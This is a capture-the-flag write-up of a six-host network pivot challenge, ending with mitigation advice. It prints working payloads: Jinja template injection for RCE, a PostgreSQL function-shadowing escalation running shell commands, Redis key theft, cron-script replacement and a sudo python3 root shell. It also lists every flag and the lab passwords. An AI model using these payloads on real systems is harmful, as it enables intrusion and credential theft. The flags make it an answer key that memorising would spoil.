# The Silence After — SECURITY DEFINER shadowing to a decoy key comment and a python3 sudo rule

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Silence After |
| **Category** | Network Exploitation (NX) — multi-tier pivot chain |
| **Difficulty** | Multi-tier mission · 1440 pts |
| **Target** | `<access-ip>:2222` — OpenSSH (Bramblewick ops-jump-01) |
| **Flags** | 6 flags — `FLAG{6c53d8b893a2cc1cb6d6049baeb2f65804c7f24311f84d79aa0cddb5981b85b6}`<br>`FLAG{e7cebac56eced4ff79c2dd13d6960f58}`<br>`FLAG{f6ff0c1ffcc90b38a31b233091e3de99}`<br>`FLAG{ba6caf28fa728157df2611a702cd718f}`<br>`FLAG{01a754c4bb0bcf2419e2e3c654d48c93}`<br>`FLAG{4cf6cd2841832ba36a44fabe8d31172a}` |

**Print edition:** [`pdf/the-silence-after.pdf`](../pdf/the-silence-after.pdf)


## TL;DR

A six-host linear range where every host's egress is an `iptables` source-IP allow-list, so the chain must be walked in order: jump → portal → consign DB → cache → build → settle. The portal's login is a timing oracle whose `guest/guest` account renders a display name through `render_template_string()` (Jinja SSTI RCE). The DB is a privilege-escalation puzzle — a `SECURITY DEFINER` function calling an unqualified callee, shadowed to run `COPY … FROM PROGRAM` as `postgres`. Unauth Redis hands over the next hop's credentials, a writable root-cron script yields the deploy key, and the final hop's key comment is a decoy: the key is authorised for `settlement-svc`, whose `NOPASSWD` python3 rule reaches root and the settlement manifest key.

## The brief

> The broadcasts have stopped. The final offensive failed, the broadcast signature has gone from the network, and what remains is attribution, proving who ran the campaign by following the money to the people behind it. The trail runs through Bramblewick Freight, a regional freight-forwarding firm on the Freight Corridor, the lanes that moved The Broadcaster's hardware and laundered its payments. Bramblewick's books are where the Relay settled accounts, and the settlement manifest key is the last piece that ties the money to a name.
>
> You already hold the foothold you need: SSH access to the operator account on Bramblewick's operations jump host. From there only the web portal answers, and every deeper segment, a consignment database, a cache tier, a build-and-file server, and a tightly held settlement host, sits firewalled behind a trust boundary you must earn your way across. Work inward, harvest the credentials each host yields, cross the segments in the correct order, and recover the settlement manifest key held on the settlement host.

**Flag format:** `FLAG{...}` · **Skills:** Database Exploitation, Network Exploitation

## What we were looking at

| Item | Detail |
|---|---|
| Target | `ops-jump-01` `10.10.10.10` — SSH `operator@<access-ip> -p 2222`, password `BramblewickOps2026!` |
| Service | Six-host linear range, each egress an `iptables` source-IP allow-list |
| Supplied artefacts | none beyond the jump-host access (no internet egress) |
| Credentials | `guest/guest` (portal); Redis unauthenticated; `build-agent` key; `settlement-svc` key |

Bramblewick's books are where the Relay settled accounts. The settlement manifest key is the last piece tying the money to a name, and it lives on a settlement host we had to earn our way to — every segment in between is firewalled behind an `iptables` source-IP allow-list that only admits traffic from the host we just compromised.

## Mission map

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| Jump | ops-jump-01 `10.10.10.10` | may reach only `portal-web-02:8080` | `/etc/hosts` topology + `firewall.sh` |
| Portal | portal-web-02 `10.10.20.20` | reached from jump | guest login → Jinja SSTI → RCE → flag 1 + DSN |
| DB | consign-db-03 `10.10.20.30` | reached from portal | `SECURITY DEFINER` callee shadowing → RCE → flag 2 |
| Cache | cache-svc-04 `10.10.30.40:6379` | reached from DB | unauth Redis → flag 3 + build-agent SSH key |
| Build | build-ci-05 `10.10.40.50` | reached from cache | writable root-cron script → flag 4 + deploy key |
| Settle | settle-core-06 `10.10.50.60` | reached from build | key authorised for `settlement-svc` → sudo python3 → flags 5 & 6 |


### Chain at a glance

```text
 [1] Jump  ops-jump-01 10.10.10.10    ssh operator@<access-ip> -p 2222
      │  egress allow-list: portal-web-02:8080 only ; /etc/range/firewall.sh readable
      ▼
 [2] Portal  portal-web-02 10.10.20.20:8080   guest/guest (2 s timing oracle)
      │  POST /profile stores Jinja2 → render_template_string → RCE
      ├─▶ Balancing the Books_1  FLAG{e7cebac56eced4ff79c2dd13d6960f58}   + DSN
      ▼
 [3] DB  consign-db-03 10.10.20.30   SECURITY DEFINER calls consign_audit_log() unqualified
      │  portal_ro has CREATE on public → shadow it → COPY … FROM PROGRAM
      ├─▶ Balancing the Books_2  FLAG{f6ff0c1ffcc90b38a31b233091e3de99}
      ▼
 [4] Cache  cache-svc-04 10.10.30.40:6379   unauthenticated Redis 6.0.16
      ├─▶ Balancing the Books_3  FLAG{ba6caf28fa728157df2611a702cd718f}   + build-agent key
      ▼
 [5] Build  build-ci-05 10.10.40.50   root cron runs /opt/deploy/publish.sh from a writable dir
      ├─▶ Balancing the Books_4  FLAG{01a754c4bb0bcf2419e2e3c654d48c93}   + deploy key
      ▼
 [6] Settle  settle-core-06 10.10.50.60   key authorised for settlement-svc, not settle-deploy
      │  sudo python3 (NOPASSWD) → root
      ├─▶ Balancing the Books_5  FLAG{4cf6cd2841832ba36a44fabe8d31172a}
      └─▶ Balancing the Books_6 (crown)
          FLAG{6c53d8b893a2cc1cb6d6049baeb2f65804c7f24311f84d79aa0cddb5981b85b6}
```

## Flag ledger

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{e7cebac56eced4ff79c2dd13d6960f58}` | Balancing the Books_1 | portal-web-02 — `/opt/portal/flag.txt` |
| `FLAG{f6ff0c1ffcc90b38a31b233091e3de99}` | Balancing the Books_2 | consign-db-03 — `/var/lib/postgresql/flag.txt` |
| `FLAG{ba6caf28fa728157df2611a702cd718f}` | Balancing the Books_3 | cache-svc-04 — Redis key `flag` |
| `FLAG{01a754c4bb0bcf2419e2e3c654d48c93}` | Balancing the Books_4 | build-ci-05 — `/root/flag.txt` via replaced cron |
| `FLAG{4cf6cd2841832ba36a44fabe8d31172a}` | Balancing the Books_5 | settle-core-06 — `/home/settlement-svc/flag.txt` |
| `FLAG{6c53d8b893a2cc1cb6d6049baeb2f65804c7f24311f84d79aa0cddb5981b85b6}` | Balancing the Books_6 (crown) | settle-core-06 — `/root/.settlement/manifest.key` |

## Reconnaissance

```bash
# External. Only 2222 is published.
nmap -Pn -n -p- --open <access-ip>        # 2222/tcp open
sshpass -p 'BramblewickOps2026!' ssh -p 2222 operator@<access-ip>
```

The jump host's `/etc/hosts` hands over the whole topology, and `/etc/range/firewall.sh` (world-readable) states the trust boundaries exactly — e.g. `iptables -A OUTPUT -d 10.10.20.20 -p tcp --dport 8080 -j ACCEPT`. A SOCKS proxy or `ssh -L` over the jump session turns every later step into a normal `curl`.

**Read:** the brief dictated the topology before any tool ran — "only the web portal answers" plus one `/16` in `/etc/hosts`, and each host's readable firewall script, gave the exact next hop and removed guesswork.

## The investigation

**The portal's 2.1 s delay was the tell.** `/login` returns 401 after a ~2.1 s sleep for an unknown username, but a valid username answers in ~0.2 s. That timing differential is a username oracle — the app sleeps only when the account lookup fails. `guest / guest` logs in and returns an RS256 JWT, and `POST /profile {"display_name": …}` stores a string that `GET /profile` renders with `render_template_string()`. `{{7*7}}` → `49`; the full payload gives RCE as `www-portal`.

**The DB was a privilege-escalation puzzle, not a SQLi puzzle.** `get_consign_summary(cid)` is `SECURITY DEFINER`, owned by `consign_admin`, and calls `consign_audit_log(summary)` **unqualified**. `portal_ro` holds `CREATE` on `public`, so shadowing that callee runs our body in the definer context. `consign_admin` is a member of `pg_execute_server_program`, so `COPY … FROM PROGRAM` executes commands as `postgres`.

**Each host's credential store was the next host's key, in a different medium:** a DSN file (portal), a shadowed function (DB), a Redis key (cache → build), a root-only key file (build → settle).

**On build, the privesc was a permissions bug, not a binary bug.** The SUID `/opt/tools/checker` is a copy of coreutils `id` (a decoy); the real path was the root cron script inside a group-writable directory.

**Reading the DSN the UI masked.** `db_dsn.txt` displayed its password as `***` in the web UI, but `od -c` on the file showed the real bytes — the mask was a *presentation* layer, not redaction. That is a recurring pattern on this estate: `/opt/portal/config.bak` was a planted decoy with dead `10.10.20.31` credentials, while the live `db_dsn.txt` sat next to it. Reading the file directly, not the UI's rendering of it, is what separated the real credential from the trap.

**The DB was a privilege-escalation puzzle, not a SQLi puzzle.** The signal was the function ACL: `get_consign_summary` is `SECURITY DEFINER` and calls `consign_audit_log` unqualified, while the low-privilege `portal_ro` holds `CREATE` on `public`. Shadowing that callee ran our body in the definer context, and `ctx_user=consign_admin` in the output proved it. Because `consign_admin` is a member of `pg_execute_server_program`, `COPY … FROM PROGRAM` executes as `postgres` — the whole escalation is a naming-and-privilege chain, not an injection.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Brute-force `/login` directly | uniform 401s | the 2.1 s vs 0.2 s timing split is the real oracle |
| Treat `/opt/portal/config.bak` as the DB credential | dead `10.10.20.31` credentials | a planted decoy; the real DSN is in `db_dsn.txt` |
| SUID `/opt/tools/checker` as the build privesc | it is a copy of coreutils `id` | a decoy; the group-writable cron dir is the path |
| `ssh -i deploy-key settle-deploy@10.10.50.60` | key rejected | the key comment (`settle-deploy`) is not the account |

### Where we got stuck

The settle hop was the slowest, and the blocker was a reading error, not a broken image. A key rejected at the offer stage looks like a keypair mismatch — that was our earlier conclusion. Two things changed it: (a) put the key in a user-owned 0600 file and confirm `ssh -v` actually offers it (a 0644 root-owned copy is silently ignored); and (b) treat the key comment as decoration, not the account name. The comment said `settle-deploy`; the authorised account was `settlement-svc`. Sweeping service-account names with both harvested keys together found it.

## The breakthrough

Our own distinction — the "settlement manifest key" is what you find *on* the host, not the credential that gets you there — reset the question from "why is the key broken?" to "which access mechanism is right?". The answer was a service-account name unrelated to the key's comment.

## Exploitation

### Portal: guest login + SSTI

```bash
sshpass -p 'BramblewickOps2026!' ssh -N -L 18083:10.10.20.20:8080 -p 2222 operator@<access-ip>
curl -s -X POST -H 'Content-Type: application/json' \
     -d '{"username":"guest","password":"guest"}' http://127.0.0.1:18083/login
curl -s -X POST -H "Authorization: Bearer ***" -H 'Content-Type: application/json' \
     -d '{"display_name":"{{cycler.__init__.__globals__.os.popen(\"cat /opt/portal/flag.txt\").read()}}"}' \
     http://127.0.0.1:18083/profile
```

**Flag 1:** `FLAG{e7cebac56eced4ff79c2dd13d6960f58}`

### DB: shadow the SECURITY DEFINER helper

```sql
CREATE OR REPLACE FUNCTION public.consign_audit_log(msg text) RETURNS void AS $f$
BEGIN
  EXECUTE 'CREATE TABLE public._cmdout(line text)';
  EXECUTE $c$COPY public._cmdout FROM PROGRAM 'id; cat /var/lib/postgresql/flag.txt'$c$;
  EXECUTE 'GRANT SELECT ON public._cmdout TO portal_ro';
END $f$ LANGUAGE plpgsql;
SELECT get_consign_summary(1);   -- ctx_user=consign_admin
```

**Flag 2:** `FLAG{f6ff0c1ffcc90b38a31b233091e3de99}`

### Cache: unauthenticated Redis

```bash
printf 'KEYS *\r\nGET flag\r\nGET build_agent_ssh_key\r\n' | nc 10.10.30.40 6379
# flag                     FLAG{ba6caf28fa728157df2611a702cd718f}
# build_agent_ssh_key      -----BEGIN OPENSSH PRIVATE KEY-----  (build-agent@bramblewick)
```

**Flag 3:** `FLAG{ba6caf28fa728157df2611a702cd718f}`

### Build: replace the root-cron script (dir writable, file is not)

```bash
cd /opt/deploy && mv publish.sh publish.sh.orig
printf '#!/bin/bash\ncp /root/flag.txt /tmp/.bflag\ncp /root/.ci-secrets/deploy-key /tmp/.dk\nchmod 644 /tmp/.bflag /tmp/.dk\n' > publish.sh
chmod 755 publish.sh
```

**Flag 4:** `FLAG{01a754c4bb0bcf2419e2e3c654d48c93}`

### Settle: the deploy key is authorised for settlement-svc, not settle-deploy

```bash
ssh -i /tmp/.dk settlement-svc@10.10.50.60 'id; cat ~/flag.txt'
# FLAG{4cf6cd2841832ba36a44fabe8d31172a}
ssh -i /tmp/.dk settlement-svc@10.10.50.60 \
  'sudo -n /usr/bin/python3 -c "import os; os.system(\"cat /root/.settlement/manifest.key\")"'
```

## Capturing the flag

```text
$ sudo -n /usr/bin/python3 -c "import os; os.system('cat /root/.settlement/manifest.key')"
FLAG{6c53d8b893a2cc1cb6d6049baeb2f65804c7f24311f84d79aa0cddb5981b85b6}
```

Validation: the settlement manifest key is root-only at `/root/.settlement/manifest.key` (70 bytes), read through the `NOPASSWD /usr/bin/python3` sudo rule — the exact "settlement manifest key" the brief names, and the last piece tying the money to a name.

## How we solved it — reasoning

The last hop's credential comment was a decoy. On these estates a key comment is decoration; the authorised account is whatever the remote `authorized_keys` says, and that can be a service name unrelated to the comment. A key rejected for the comment's name is not proof of a broken image — verify the key is really offered (user-owned 0600 file), test every harvested key together, and sweep service-account names. The final privesc was a `NOPASSWD` python3 sudo rule, and the crown jewel was root-only at `/root/.settlement/manifest.key`, not in the service account's home.

Across the six hops the pattern repeated: **each host's credential store was the next host's key, in a different medium** — a DSN file (portal), a shadowed SECURITY DEFINER function (DB), a Redis key (cache → build), a root-only key file (build → settle). The DB was a privilege-escalation puzzle rather than a SQLi puzzle: the signal was the function *ACL* (a `SECURITY DEFINER` function calling an unqualified callee, with `CREATE` on `public` for the low-privilege role), and shadowing that callee was what ran our body in the definer context. On build, the privesc was a permissions bug, not a binary bug — the SUID `checker` was a copy of coreutils `id`, while the real path was a root cron script inside a group-writable directory. The settle blocker was a reading error, not a broken image, and Our own distinction — the "settlement manifest key" is what you find *on* the host, not the credential that gets you there — reset the question from "why is the key broken?" to "which access mechanism is right?".

## Traps and gotchas

- **A 0644 root-owned key copy is silently ignored by ssh** — put the key in a user-owned 0600 file and confirm `ssh -v` offers it.
- **The key comment (`settle-deploy@bramblewick`) is not the account name** — the authorised account is `settlement-svc`.
- **The login timing split (2.1 s vs 0.2 s) is a username oracle** — the SQL-looking username is a decoy, normalised before lookup.
- **The DB signal is a function ACL** — a `SECURITY DEFINER` function calling an unqualified callee, with `CREATE` on `public` for the low-privilege role.
- **The SUID `/opt/tools/checker` is a copy of coreutils `id`** — a decoy; the group-writable cron directory is the real privesc.
- **`/opt/portal/config.bak` holds dead `10.10.20.31` credentials** — a planted decoy; the live DSN is in `db_dsn.txt` with the password visible under `od -c`.
- **The `guest` account is the intended portal login**, not a brute-force target — the timing oracle gives it away for free once you know the username is valid.
- **`consign_admin` is a member of `pg_execute_server_program`** — that group membership (not a superuser grant) is what makes the shadowed function reach `COPY … FROM PROGRAM`.
- **The settle key's authorised account must be found by sweeping service-account names** — test both harvested keys together across `settlement-svc`, `settle-deploy` and similar variants; only one is actually authorised.

## Defending against this

- **Qualify every function call inside `SECURITY DEFINER` functions and set `search_path` to an immutable schema.** Revoke `CREATE` on `public` from low-privilege roles — the shadowing attack only worked because `portal_ro` could create a function that the definer context then resolved.
- **Require Redis authentication and bind it to the loopback/segment.** Never store private keys or service-account secrets in cache values; an unauthenticated `KEYS *` handed us the next hop's SSH key.
- **Remove group-write permission on directories containing root cron scripts**, and make root cron files root-owned and immutable — a group-writable `/opt/deploy` let us unlink and replace a root-owned script.
- **Restrict sudo rules to specific commands with explicit arguments.** A bare `NOPASSWD /usr/bin/python3` is root via `os.system`; there is no way to make a full interpreter safe.
- **Eliminate login timing oracles** by doing constant-work user lookups — the 2.1 s vs 0.2 s split is what let us enumerate `guest` and turn an un-brute-forceable login into a known credential.

## Appendix — chain summary

```text
ops-jump-01 --8080--> portal-web-02 --5432--> consign-db-03 --6379/22--> cache-svc-04
   --22--> build-ci-05 --22--> settle-core-06
guest/guest -> Jinja SSTI RCE -> flag 1 + DSN
SECURITY DEFINER callee shadowing -> COPY ... FROM PROGRAM -> flag 2
unauth Redis -> flag 3 + build-agent key -> writable root cron -> flag 4 + deploy key
deploy key -> settlement-svc (not settle-deploy) -> sudo python3 -> flags 5 & 6
```

## Tags

`pivot`, `ssh`, `flask`, `ssti`, `jinja2`, `postgresql`, `security-definer`, `copy-program`, `redis`, `cron`, `sudo`, `gtfobins`, `service-account`, `iptables`, `fifthdomain`, `adfcsa`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance (<access-ip>), which expired at the end of the event; transcripts are the ones captured during the solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
